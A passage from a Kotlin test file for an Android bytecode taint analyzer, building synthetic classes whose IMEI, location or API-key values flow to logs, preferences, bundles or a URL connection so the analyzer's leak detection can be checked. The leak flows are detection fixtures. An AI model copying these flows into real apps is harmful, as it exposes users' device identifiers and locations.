                    "Lcom/test/MyTask;", "doInBackground", listOf(ImmutableMethodParameter("[Ljava/lang/String;", null, null)), "Ljava/lang/Void;",
                    AccessFlags.PROTECTED.value, null, null,
                    ImmutableMethodImplementation(
                        4,
                        listOf(
                            ImmutableInstruction11n(Opcode.CONST_4, 0, 0),
                            ImmutableInstruction23x(Opcode.AGET_OBJECT, 1, 3, 0),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("task")),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 2, 0, 1, 0, 0, 0, logD),
                            ImmutableInstruction11n(Opcode.CONST_4, 0, 0),
                            ImmutableInstruction11x(Opcode.RETURN_OBJECT, 0)
                        ),
                        null, null
                    )
                )
            )
        )

        // 2. Handler subclass (stored into typed `Landroid/os/Handler;` field!)
        val myHandler = ImmutableClassDef(
            "Lcom/test/MyHandler;", AccessFlags.PUBLIC.value, "Landroid/os/Handler;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/MyHandler;", "<init>", emptyList(), "V", AccessFlags.PUBLIC.value or AccessFlags.CONSTRUCTOR.value, null, null,
                    ImmutableMethodImplementation(1, listOf(ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 0, 0, 0, 0, 0, objInit), ImmutableInstruction10x(Opcode.RETURN_VOID)), null, null)
                ),
                ImmutableMethod(
                    "Lcom/test/MyHandler;", "handleMessage", listOf(ImmutableMethodParameter("Landroid/os/Message;", null, null)), "V",
                    AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        4,
                        listOf(
                            ImmutableInstruction22c(Opcode.IGET_OBJECT, 0, 3, msgObjField),
                            ImmutableInstruction21c(Opcode.CHECK_CAST, 0, ImmutableTypeReference("Ljava/lang/String;")),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("looper")),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 2, 1, 0, 0, 0, 0, logD),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        // 3. OnSharedPreferenceChangeListener (scoped to "prefs_secret", while OtherListener is on "prefs_other")
        val secretPrefListener = ImmutableClassDef(
            "Lcom/test/SecretPrefListener;", AccessFlags.PUBLIC.value, "Ljava/lang/Object;",
            listOf("Landroid/content/SharedPreferences\$OnSharedPreferenceChangeListener;"), null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/SecretPrefListener;", "<init>", emptyList(), "V", AccessFlags.PUBLIC.value or AccessFlags.CONSTRUCTOR.value, null, null,
                    ImmutableMethodImplementation(1, listOf(ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 0, 0, 0, 0, 0, objInit), ImmutableInstruction10x(Opcode.RETURN_VOID)), null, null)
                ),
                ImmutableMethod(
                    "Lcom/test/SecretPrefListener;", "onSharedPreferenceChanged",
                    listOf(
                        ImmutableMethodParameter("Landroid/content/SharedPreferences;", null, null),
                        ImmutableMethodParameter("Ljava/lang/String;", null, null)
                    ),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        5,
                        listOf(
                            // v2=this, v3=prefs, v4=key
                            ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("")),
                            ImmutableInstruction35c(Opcode.INVOKE_INTERFACE, 3, 3, 4, 0, 0, 0, spGet),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 1),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("pref")),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 2, 0, 1, 0, 0, 0, logD),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )
        val otherPrefListener = ImmutableClassDef(
            "Lcom/test/OtherPrefListener;", AccessFlags.PUBLIC.value, "Ljava/lang/Object;",
            listOf("Landroid/content/SharedPreferences\$OnSharedPreferenceChangeListener;"), null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/OtherPrefListener;", "<init>", emptyList(), "V", AccessFlags.PUBLIC.value or AccessFlags.CONSTRUCTOR.value, null, null,
                    ImmutableMethodImplementation(1, listOf(ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 0, 0, 0, 0, 0, objInit), ImmutableInstruction10x(Opcode.RETURN_VOID)), null, null)
                ),
                ImmutableMethod(
                    "Lcom/test/OtherPrefListener;", "onSharedPreferenceChanged",
                    listOf(
                        ImmutableMethodParameter("Landroid/content/SharedPreferences;", null, null),
                        ImmutableMethodParameter("Ljava/lang/String;", null, null)
                    ),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    secretPrefListener.methods.last().implementation
                )
            )
        )

        // 4. Activity wiring all 5 channels
        val chanAct = ImmutableClassDef(
            "Lcom/test/ChanAct;", AccessFlags.PUBLIC.value, "Landroid/app/Activity;", null, null, null,
            listOf(ImmutableField("Lcom/test/ChanAct;", "h", "Landroid/os/Handler;", AccessFlags.PRIVATE.value, null, null, null)),
            listOf(
                ImmutableMethod(
                    "Lcom/test/ChanAct;", "runAll", listOf(ImmutableMethodParameter("Landroid/telephony/TelephonyManager;", null, null)),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        8,
                        listOf(
                            // v6=this, v7=tm
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 7, 0, 0, 0, 0, getDeviceId),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            // AsyncTask.execute(new String[]{imei})
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 1, ImmutableTypeReference("Lcom/test/MyTask;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 1, 0, 0, 0, 0, ImmutableMethodReference("Lcom/test/MyTask;", "<init>", emptyList(), "V")),
                            ImmutableInstruction11n(Opcode.CONST_4, 2, 1),
                            ImmutableInstruction22c(Opcode.NEW_ARRAY, 3, 2, ImmutableTypeReference("[Ljava/lang/String;")),
                            ImmutableInstruction11n(Opcode.CONST_4, 2, 0),
                            ImmutableInstruction23x(Opcode.APUT_OBJECT, 0, 3, 2),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 1, 3, 0, 0, 0, asyncExec),
                            // Handler: this.h = new MyHandler(); msg = Message.obtain(); msg.obj = imei; this.h.sendMessage(msg)
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 1, ImmutableTypeReference("Lcom/test/MyHandler;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 1, 0, 0, 0, 0, ImmutableMethodReference("Lcom/test/MyHandler;", "<init>", emptyList(), "V")),
                            ImmutableInstruction22c(Opcode.IPUT_OBJECT, 1, 6, handlerField),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 0, 0, 0, 0, 0, 0, msgObtain),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 2),
                            ImmutableInstruction22c(Opcode.IPUT_OBJECT, 0, 2, msgObjField),
                            ImmutableInstruction22c(Opcode.IGET_OBJECT, 3, 6, handlerField),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 3, 2, 0, 0, 0, handlerSend),
                            // SharedPreferences: register SecretPrefListener on "prefs_secret" and write imei; register OtherPrefListener on "prefs_other" (no write)
                            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("prefs_secret")),
                            ImmutableInstruction11n(Opcode.CONST_4, 2, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 6, 1, 2, 0, 0, getSp),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 3),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 4, ImmutableTypeReference("Lcom/test/SecretPrefListener;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 4, 0, 0, 0, 0, ImmutableMethodReference("Lcom/test/SecretPrefListener;", "<init>", emptyList(), "V")),
                            ImmutableInstruction35c(Opcode.INVOKE_INTERFACE, 2, 3, 4, 0, 0, 0, spReg),
                            ImmutableInstruction35c(Opcode.INVOKE_INTERFACE, 1, 3, 0, 0, 0, 0, spEdit),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 4),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 5, ImmutableStringReference("k")),
                            ImmutableInstruction35c(Opcode.INVOKE_INTERFACE, 3, 4, 5, 0, 0, 0, spPut),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("prefs_other")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 6, 1, 2, 0, 0, getSp),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 3),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 4, ImmutableTypeReference("Lcom/test/OtherPrefListener;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 4, 0, 0, 0, 0, ImmutableMethodReference("Lcom/test/OtherPrefListener;", "<init>", emptyList(), "V")),
                            ImmutableInstruction35c(Opcode.INVOKE_INTERFACE, 2, 3, 4, 0, 0, 0, spReg),
                            // URL(imei).openConnection() -> NETWORK_LEAK
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 1, ImmutableTypeReference("Ljava/net/URL;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 1, 0, 0, 0, 0, urlInit),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 1, 0, 0, 0, 0, urlOpen),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                ImmutableMethod(
                    "Lcom/test/ChanAct;", "onSaveInstanceState", listOf(ImmutableMethodParameter("Landroid/os/Bundle;", null, null)),
                    "V", AccessFlags.PROTECTED.value, null, null,
                    ImmutableMethodImplementation(
                        5,
                        listOf(
                            // v3=this, v4=outState
                            ImmutableInstruction11n(Opcode.CONST_4, 0, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 0, 0, 0, 0, 0, getDeviceId),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 1),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("saved_imei")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 4, 2, 1, 0, 0, bundlePut),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                ImmutableMethod(
                    "Lcom/test/ChanAct;", "onRestoreInstanceState", listOf(ImmutableMethodParameter("Landroid/os/Bundle;", null, null)),
                    "V", AccessFlags.PROTECTED.value, null, null,
                    ImmutableMethodImplementation(
                        4,
                        listOf(
                            // v2=this, v3=savedState
                            ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("saved_imei")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 3, 0, 0, 0, 0, bundleGet),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 1),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("state")),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 2, 0, 1, 0, 0, 0, logD),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        val hits = runDeepAnalyzer(buildDexClasses(myTask, myHandler, secretPrefListener, otherPrefListener, chanAct))
            .filter { it.category == "SENSITIVE_DATA_LEAK" }
        assertThat(hits.map { "${it.sourceClass}:${it.sourceMethod}" }).containsExactly(
            "Lcom/test/MyTask;:doInBackground",
            "Lcom/test/MyHandler;:handleMessage",
            "Lcom/test/SecretPrefListener;:onSharedPreferenceChanged",
            "Lcom/test/ChanAct;:runAll",
            "Lcom/test/ChanAct;:onRestoreInstanceState"
        )
    }

    @Test
    fun `DeepBytecodeSecurityAnalyzer traces Location fields through StringBuilder and rejects post-toString appends`() {
        val getLat = ImmutableMethodReference("Landroid/location/Location;", "getLatitude", emptyList(), "D")
        val doubleToStr = ImmutableMethodReference("Ljava/lang/Double;", "toString", listOf("D"), "Ljava/lang/String;")
        val sbInit = ImmutableMethodReference("Ljava/lang/StringBuilder;", "<init>", emptyList(), "V")
        val sbAppend = ImmutableMethodReference("Ljava/lang/StringBuilder;", "append", listOf("Ljava/lang/String;"), "Ljava/lang/StringBuilder;")
        val sbToStr = ImmutableMethodReference("Ljava/lang/StringBuilder;", "toString", emptyList(), "Ljava/lang/String;")
        val logD = ImmutableMethodReference("Landroid/util/Log;", "d", listOf("Ljava/lang/String;", "Ljava/lang/String;"), "I")
        val latField = ImmutableFieldReference("Lcom/test/LocAct;", "lat", "Ljava/lang/String;")

        val locAct = ImmutableClassDef(
            "Lcom/test/LocAct;", AccessFlags.PUBLIC.value, "Landroid/app/Activity;",
            listOf("Landroid/location/LocationListener;"), null, null,
            listOf(ImmutableField("Lcom/test/LocAct;", "lat", "Ljava/lang/String;", AccessFlags.PRIVATE.value, null, null, null)),
            listOf(
                ImmutableMethod(
                    "Lcom/test/LocAct;", "onLocationChanged", listOf(ImmutableMethodParameter("Landroid/location/Location;", null, null)),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        5,
                        listOf(
                            // v3=this, v4=loc
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 4, 0, 0, 0, 0, getLat),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_WIDE, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 2, 0, 1, 0, 0, 0, doubleToStr),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 2),
                            ImmutableInstruction22c(Opcode.IPUT_OBJECT, 2, 3, latField),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                // Positive: StringBuilder().append("Lat=").append(this.lat).toString() -> Log.d
                ImmutableMethod(
                    "Lcom/test/LocAct;", "onResumeLeak", emptyList(), "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        4,
                        listOf(
                            // v3=this
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Ljava/lang/StringBuilder;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 0, 0, 0, 0, 0, sbInit),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("Lat=")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 0, 1, 0, 0, 0, sbAppend),
                            ImmutableInstruction22c(Opcode.IGET_OBJECT, 2, 3, latField),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 0, 2, 0, 0, 0, sbAppend),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 0, 0, 0, 0, 0, sbToStr),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 2),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 2, 1, 2, 0, 0, 0, logD),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                // Negative: toString() happens BEFORE sb.append(this.lat) -> MUST NOT leak backward!
                ImmutableMethod(
                    "Lcom/test/LocAct;", "onResumeSafeOrder", emptyList(), "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        4,
                        listOf(
                            // v3=this
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Ljava/lang/StringBuilder;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 0, 0, 0, 0, 0, sbInit),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("header")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 0, 1, 0, 0, 0, sbAppend),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 0, 0, 0, 0, 0, sbToStr),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 2),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 2, 1, 2, 0, 0, 0, logD),
                            ImmutableInstruction22c(Opcode.IGET_OBJECT, 2, 3, latField),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 0, 2, 0, 0, 0, sbAppend),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        val hits = runDeepAnalyzer(buildDexClasses(locAct)).filter { it.category == "SENSITIVE_DATA_LEAK" }
        assertThat(hits.map { it.sourceMethod }).containsExactly("onResumeLeak")
    }

    @Test
    fun `DeepBytecodeSecurityAnalyzer isolates R8 horizontal class merging arms via immutable discriminant tags`() {
        val getDeviceId = ImmutableMethodReference("Landroid/telephony/TelephonyManager;", "getDeviceId", emptyList(), "Ljava/lang/String;")
        val logD = ImmutableMethodReference("Landroid/util/Log;", "d", listOf("Ljava/lang/String;", "Ljava/lang/String;"), "I")
        val objInit = ImmutableMethodReference("Ljava/lang/Object;", "<init>", emptyList(), "V")
        val threadInit = ImmutableMethodReference("Ljava/lang/Thread;", "<init>", listOf("Ljava/lang/Runnable;"), "V")
        val tagField = ImmutableFieldReference("Lcom/test/MergedRunnable;", "n", "B")
        val payloadField = ImmutableFieldReference("Lcom/test/MergedRunnable;", "p", "Ljava/lang/Object;")
        val mergedInitRef = ImmutableMethodReference("Lcom/test/MergedRunnable;", "<init>", listOf("Ljava/lang/Object;", "B"), "V")

        // R8-style merged Runnable class: immutable byte tag `n` written only in `<init>`,
        // dispatched via PACKED_SWITCH in `run()`: arm 0 logs `this.p`, arm 1 is a benign no-op.
        val mergedClass = ImmutableClassDef(
            "Lcom/test/MergedRunnable;", AccessFlags.PUBLIC.value or AccessFlags.FINAL.value, "Ljava/lang/Object;",
            listOf("Ljava/lang/Runnable;"), null, null,
            listOf(
                ImmutableField("Lcom/test/MergedRunnable;", "n", "B", AccessFlags.PUBLIC.value or AccessFlags.FINAL.value, null, null, null),
                ImmutableField("Lcom/test/MergedRunnable;", "p", "Ljava/lang/Object;", AccessFlags.PUBLIC.value or AccessFlags.FINAL.value, null, null, null)
            ),
            listOf(
                ImmutableMethod(
                    "Lcom/test/MergedRunnable;", "<init>",
                    listOf(
                        ImmutableMethodParameter("Ljava/lang/Object;", null, null),
                        ImmutableMethodParameter("B", null, null)
                    ),
                    "V", AccessFlags.PUBLIC.value or AccessFlags.CONSTRUCTOR.value, null, null,
                    ImmutableMethodImplementation(
                        3,
                        listOf(
                            // v0=this, v1=payload, v2=tag
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 0, 0, 0, 0, 0, objInit),
                            ImmutableInstruction22c(Opcode.IPUT_OBJECT, 1, 0, payloadField),
                            ImmutableInstruction22c(Opcode.IPUT_BYTE, 2, 0, tagField),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                ImmutableMethod(
                    "Lcom/test/MergedRunnable;", "run", emptyList(), "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        4,
                        listOf(
                            // 0 @0 (2u): iget-byte v0, v3, MergedRunnable->n:B
                            ImmutableInstruction22c(Opcode.IGET_BYTE, 0, 3, tagField),
                            // 1 @2 (3u): packed-switch v0, +16 (-> @18 payload)
                            ImmutableInstruction31t(Opcode.PACKED_SWITCH, 0, 16),
                            // 2 @5 (1u): default: return-void
                            ImmutableInstruction10x(Opcode.RETURN_VOID),
                            // 3 @6 (2u): arm 0 (+4 from @2): iget-object v1, v3, MergedRunnable->p:Object
                            ImmutableInstruction22c(Opcode.IGET_OBJECT, 1, 3, payloadField),
                            // 4 @8 (2u): check-cast v1, String
                            ImmutableInstruction21c(Opcode.CHECK_CAST, 1, ImmutableTypeReference("Ljava/lang/String;")),
                            // 5 @10 (2u): const-string v2, "arm0"
                            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("arm0")),
                            // 6 @12 (3u): Log.d(v2, v1)
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 2, 2, 1, 0, 0, 0, logD),
                            // 7 @15 (1u): return-void
                            ImmutableInstruction10x(Opcode.RETURN_VOID),
                            // 8 @16 (1u): arm 1 (+14 from @2): benign no-op arm
                            ImmutableInstruction10x(Opcode.NOP),
                            // 9 @17 (1u): return-void
                            ImmutableInstruction10x(Opcode.RETURN_VOID),
                            // 10 @18: packed-switch-payload for keys 0 (-> @6, +4) and 1 (-> @16, +14)
                            ImmutablePackedSwitchPayload(listOf(ImmutableSwitchElement(0, 4), ImmutableSwitchElement(1, 14)))
                        ),
                        null, null
                    )
                )
            )
        )

        fun buildLauncher(clsName: String, tagByte: Int): ImmutableClassDef {
            val helperRef = ImmutableMethodReference(clsName, "launchHelper", listOf("Ljava/lang/String;"), "V")
            return ImmutableClassDef(
                clsName, AccessFlags.PUBLIC.value, "Ljava/lang/Object;", null, null, null, null,
                listOf(
                    ImmutableMethod(
                        clsName, "launchHelper", listOf(ImmutableMethodParameter("Ljava/lang/String;", null, null)), "V",
                        AccessFlags.PUBLIC.value, null, null,
                        ImmutableMethodImplementation(
                            5,
                            listOf(
                                // v3=this, v4=secret
                                ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Lcom/test/MergedRunnable;")),
                                ImmutableInstruction11n(Opcode.CONST_4, 1, tagByte),
                                ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 3, 0, 4, 1, 0, 0, mergedInitRef),
                                ImmutableInstruction21c(Opcode.NEW_INSTANCE, 2, ImmutableTypeReference("Ljava/lang/Thread;")),
                                ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 2, 0, 0, 0, 0, threadInit),
                                ImmutableInstruction10x(Opcode.RETURN_VOID)
                            ),
                            null, null
                        )
                    ),
                    ImmutableMethod(
                        clsName, "trigger", listOf(ImmutableMethodParameter("Landroid/telephony/TelephonyManager;", null, null)), "V",
                        AccessFlags.PUBLIC.value, null, null,
                        ImmutableMethodImplementation(
                            4,
                            listOf(
                                // v2=this, v3=tm
                                ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 3, 0, 0, 0, 0, getDeviceId),
                                ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                                ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 2, 0, 0, 0, 0, helperRef),
                                ImmutableInstruction10x(Opcode.RETURN_VOID)
                            ),
                            null, null
                        )
                    )
                )
            )
        }

        // Case 1: secret flows ONLY into tag=1 (benign no-op arm) -> MUST NOT bleed into arm 0's Log.d!
        val safeHits = runDeepAnalyzer(buildDexClasses(mergedClass, buildLauncher("Lcom/test/SafeLauncher;", tagByte = 1)))
            .filter { it.category == "SENSITIVE_DATA_LEAK" }
        assertThat(safeHits).isEmpty()

        // Case 2: secret flows into tag=0 (leaky Log.d arm) -> MUST detect SENSITIVE_DATA_LEAK in MergedRunnable.run!
        val leakHits = runDeepAnalyzer(buildDexClasses(mergedClass, buildLauncher("Lcom/test/LeakLauncher;", tagByte = 0)))
            .filter { it.category == "SENSITIVE_DATA_LEAK" }
        assertThat(leakHits.map { "${it.sourceClass}:${it.sourceMethod}" }).containsExactly(
            "Lcom/test/MergedRunnable;:run"
        )
    }

    // ==================== Unified Bytecode Engine Extractor Tests ====================

    private fun testEngine(
        classIndex: Map<String, DexBackedClassDef> = emptyMap(),
        classHierarchy: Map<String, String> = classIndex.mapValues { (_, c) -> c.superclass ?: "Ljava/lang/Object;" },
        resourceStringsById: Map<Int, String> = emptyMap()
    ): InterproceduralTaintEngine = InterproceduralTaintEngine(
        classHierarchy = classHierarchy,
        classIndex = classIndex,
        resourceStringsById = resourceStringsById
    )

    @Test
    fun `UrlExtractor resolves resource strings and prunes dead branches via MethodContext`() {
        val getStringRef = ImmutableMethodReference(
            "Landroid/content/Context;", "getString", listOf("I"), "Ljava/lang/String;"
        )
        val builderInit = ImmutableMethodReference("Lokhttp3/Request\$Builder;", "<init>", emptyList(), "V")
        val builderUrl = ImmutableMethodReference(
            "Lokhttp3/Request\$Builder;", "url", listOf("Ljava/lang/String;"), "Lokhttp3/Request\$Builder;"
        )
        val clientCls = ImmutableClassDef(
            "Lcom/test/ResUrlClient;", AccessFlags.PUBLIC.value, "Ljava/lang/Object;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/ResUrlClient;", "call",
                    listOf(ImmutableMethodParameter("Landroid/content/Context;", null, null)),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        6, // v0..v3 locals, v4=this, v5=ctx
                        listOf(
                            // idx 0 (addr 0, 3u): const v1, 0x7f100001
                            ImmutableInstruction31i(Opcode.CONST, 1, 0x7f100001),
                            // idx 1 (addr 3, 3u): invoke-virtual {v5, v1}, Context.getString(I)
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 5, 1, 0, 0, 0, getStringRef),
                            // idx 2 (addr 6, 1u): move-result-object v2
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 2),
                            // idx 3 (addr 7, 2u): new-instance v0, Request$Builder
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Lokhttp3/Request\$Builder;")),
                            // idx 4 (addr 9, 3u): invoke-direct {v0}, <init>
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 0, 0, 0, 0, 0, builderInit),
                            // idx 5 (addr 12, 3u): invoke-virtual {v0, v2}, url(String)
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 0, 2, 0, 0, 0, builderUrl),
                            // idx 6 (addr 15, 1u): move-result-object v0
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            // idx 7 (addr 16, 1u): const/4 v3, 0
                            ImmutableInstruction11n(Opcode.CONST_4, 3, 0),
                            // idx 8 (addr 17, 2u): if-eqz v3, +7 -> addr 24 (idx 11: return-void)
                            ImmutableInstruction21t(Opcode.IF_EQZ, 3, 7),
                            // idx 9 (addr 19, 2u): DEAD const-string v2, "https://dead.example.com/never"
                            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("https://dead.example.com/never")),
                            // idx 10 (addr 21, 3u): DEAD invoke-virtual {v0, v2}, url(String)
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 0, 2, 0, 0, 0, builderUrl),
                            // idx 11 (addr 24, 1u): return-void
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        val classes = buildDexClasses(clientCls)
        val eng = testEngine(
            classIndex = classes,
            resourceStringsById = mapOf(0x7f100001 to "https://api.prod.example.com/v1/users")
        )
        val extractor = UrlExtractor(eng)
        val cls = classes["Lcom/test/ResUrlClient;"]!!
        extractor.process(cls, MethodContext.buildForClass(cls, eng))

        assertThat(extractor.getResults().map { it.fullUrl })
            .containsExactly("https://api.prod.example.com/v1/users")
    }

    @Test
    fun `SensitiveStringFlowAnalyzer tracks heap fields HashMap resources and prunes dead branches`() {
        val secret = "AIzaSyUnifiedTestKey1234567890abcdef123"
        val resSecret = "AIzaSyResourceKey9876543210zyxwvu987654"
        val objInit = ImmutableMethodReference("Ljava/lang/Object;", "<init>", emptyList(), "V")
        val holderField = ImmutableFieldReference("Lcom/test/KeyHolder;", "apiKey", "Ljava/lang/String;")
        val holderGet = ImmutableMethodReference("Lcom/test/KeyHolder;", "getKey", emptyList(), "Ljava/lang/String;")
        val mapInit = ImmutableMethodReference("Ljava/util/HashMap;", "<init>", emptyList(), "V")
        val mapPut = ImmutableMethodReference("Ljava/util/HashMap;", "put", listOf("Ljava/lang/Object;", "Ljava/lang/Object;"), "Ljava/lang/Object;")
        val mapGet = ImmutableMethodReference("Ljava/util/HashMap;", "get", listOf("Ljava/lang/Object;"), "Ljava/lang/Object;")
        val builderInit = ImmutableMethodReference("Lokhttp3/Request\$Builder;", "<init>", emptyList(), "V")
        val builderUrl = ImmutableMethodReference("Lokhttp3/Request\$Builder;", "url", listOf("Ljava/lang/String;"), "Lokhttp3/Request\$Builder;")
        val builderAddHeader = ImmutableMethodReference("Lokhttp3/Request\$Builder;", "addHeader", listOf("Ljava/lang/String;", "Ljava/lang/String;"), "Lokhttp3/Request\$Builder;")
        val ctxGetStr = ImmutableMethodReference("Landroid/content/Context;", "getString", listOf("I"), "Ljava/lang/String;")

        val holderCls = ImmutableClassDef(
            "Lcom/test/KeyHolder;", AccessFlags.PUBLIC.value, "Ljava/lang/Object;", null, null, null,
            listOf(ImmutableField("Lcom/test/KeyHolder;", "apiKey", "Ljava/lang/String;", AccessFlags.PRIVATE.value, null, null, null)),
            listOf(
                ImmutableMethod(
                    "Lcom/test/KeyHolder;", "<init>", emptyList(), "V",
                    AccessFlags.PUBLIC.value or AccessFlags.CONSTRUCTOR.value, null, null,
                    ImmutableMethodImplementation(
                        2, // v0 local, v1 this
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 1, 0, 0, 0, 0, objInit),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference(secret)),
                            ImmutableInstruction22c(Opcode.IPUT_OBJECT, 0, 1, holderField),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                ImmutableMethod(
                    "Lcom/test/KeyHolder;", "getKey", emptyList(), "Ljava/lang/String;",
                    AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        2,
                        listOf(
